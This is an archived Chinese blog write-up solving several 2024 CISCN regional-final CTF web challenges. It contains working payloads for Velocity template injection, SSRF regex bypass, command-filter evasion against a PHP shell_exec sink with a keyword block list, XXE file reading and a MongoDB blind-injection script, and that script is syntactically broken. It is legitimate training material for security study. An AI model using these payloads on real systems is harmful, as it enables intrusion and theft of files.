---
title: 2024 ciscn各赛区决赛复现(未完)
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/07/04/2024ciscn%E5%90%84%E8%B5%9B%E5%8C%BA%E5%86%B3%E8%B5%9B%E5%A4%8D%E7%8E%B0
published_at: '2024-07-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 2024 ciscn各赛区决赛复现(未完) 感谢很多师傅 拿到了很多赛区的附件 还好是awdp 能拿到附件 西南赛区ezssti 存在Velocity模板注入,day month 可以控制 注意到mouth存在简单的waf 判断是否为空如果不为空,直接使用Integer.parseInt进行强制类型转换
  转换成数字 注...
license: 版权归原作者所有
content_hash: sha256:1d5023e3c9145b1d005dec3eacdbc0a700b6cba1eacf001f2f894c432bb399e1
---

> **原文标题**：2024 ciscn各赛区决赛复现(未完)
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/07/04/2024ciscn%E5%90%84%E8%B5%9B%E5%8C%BA%E5%86%B3%E8%B5%9B%E5%A4%8D%E7%8E%B0>
> **发布日期**：2024-07-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 感谢很多师傅 拿到了很多赛区的附件 还好是awdp 能拿到附件

## 西南赛区

### ezssti

![image-20240704182013615](./images/01.webp)

存在Velocity模板注入,day month 可以控制

注意到mouth存在简单的waf

![image-20240704184423105](./images/02.webp)

判断是否为空如果不为空,直接使用Integer.parseInt进行强制类型转换 转换成数字

注意到 day参数没有waf 直接打就行

![image-20240704184209018](./images/03.webp)

```java
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")
```

### flaskweb

存在ssti注入

![image-20240704192900724](./images/04.webp)

注意到加入的路径 aes解密一次之后直接渲染

aes密钥已经给出

![image-20240704193139200](./images/05.webp)

直接一把梭就行

![image-20240704193243863](./images/06.webp)

添加路劲即可rce

![](./images/07.webp)

### ssrf2rce

满足正则就行

```
http://ciscn.asa?@127.0.0.1/flag.php/look
```

得到lag.php出来 能看到存在如下文件

![image-20240704193549731](./images/08.webp)

访问 源码

```php
<?php
function executeComand($command) {
    if (preg_match('/cat| |\\\\|\${IFS}|%09|\$[*@x]|tac|bat|more|less|nl|od|sed|awk|perl|python|ruby|xxd|hexdump|string/', $command)) {
        return "Hacker!!!";
    }

    $output = shell_exec($command);
    if ($output === null) {
        return "uhhhh";
    }

    return $output;
}

$command = isset($_GET['command']) ? $_GET['command'] : '';

if (!empty($command)) {
    $result = executeCommand($command);
    echo nl2br(htmlspecialchars($result, ENT_QUOTES, 'UTF-8'));
} else {
    echo highlight_file(__FILE__, true);
}
?>
```

直接给了rce 但是需要过滤了很多，同时shell_exec 是没有回显的命令执行点

可以使用l\s | tee 1 把flag文件名字写入1文件中 然后使用ca\t /flag | tee2 实现文件写入读取

主要是空格被过滤了很麻烦

可以使用<>代替空格，$IFS也行

### zwphpc

存在back.rar 里面是源码

查看recode.php 注意到

![image-20240704200408617](./images/09.webp)

可以根据hostname ip port 将相关的xml文件写入

注意到在search.php里面存在xxe

![image-20240704200512165](./images/10.webp)

写一个恶意的xml文件进去 然后造成xxe即可

```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag">]><host><hostname>&xxe;</hostname><ip>254.131.25.69</ip><port>10086</port></host>
```

### weblog

存在sql注入

![image-20240704201426906](./images/11.webp)

这里存在sprintf函数 查查

```
sprintf() 函数把格式化的字符串写入变量中。

arg1、arg2、++ 参数将被插入到主字符串中的百分号（%）符号处。该函数是逐步执行的。在第一个 % 符号处，插入 arg1，在第二个 % 符号处，插入 arg2，依此类推。
```

这里没有预处理 可以直接注入

注意到有一个这样的文件

![image-20240704201907734](./images/12.webp)

这里可以直接控制host username password 啥的 可以fakeMySQL load data读取任意文件

## 华南赛区

> 只要到了题 拿附件名字做

### ezjava

初赛差不多的题目 打sqlite jdbc rce即可

看到别的师傅的吐槽 可以直接fakemysql loaddata读取flag

### archive-php

直接先工具跑一下各种危险函数

![image-20240706092942053](./images/13.webp)

存在一个直接的后门

![image-20240706094021560](./images/14.webp)

审计路由

看到一个类似xxe的 可惜禁止了外部实体

![image-20240706100746370](./images/15.webp)

其他也没看出啥 路由写的看不懂 回头花点时间搞一下

## 华中赛区

> 华中赛区的题目都挺难的

### ezjava

看登录的逻辑

![image-20240707152104163](./images/16.webp)

主要就是获取到账号密码 然后进入查询 如果密码符合 就获取flag

注意到后端使用的是mongodb

盲注即可

```python
import requests
import urllib3
import string
import urllib
urllib3.disable_warnings()
username="admin"
password=""
target = 'http://127.0.0.1:8080/login'
headers = {'content-type': 'application/json'}
while True:
    for c in string.printable:
        if c not in ['*','+','.','?','|']:
            payload = '{"username": {"$eq": "%s"}, "password": {"$regex": "^%s" }}' % (username, password + c)
            r = requests.post(target, data = payload, headers = headers)
            if "username or password incorrect" in r.text
                print("" % (password+c))
                password += cs
```

### aj-report

> 题目有点难 后面就没细看了
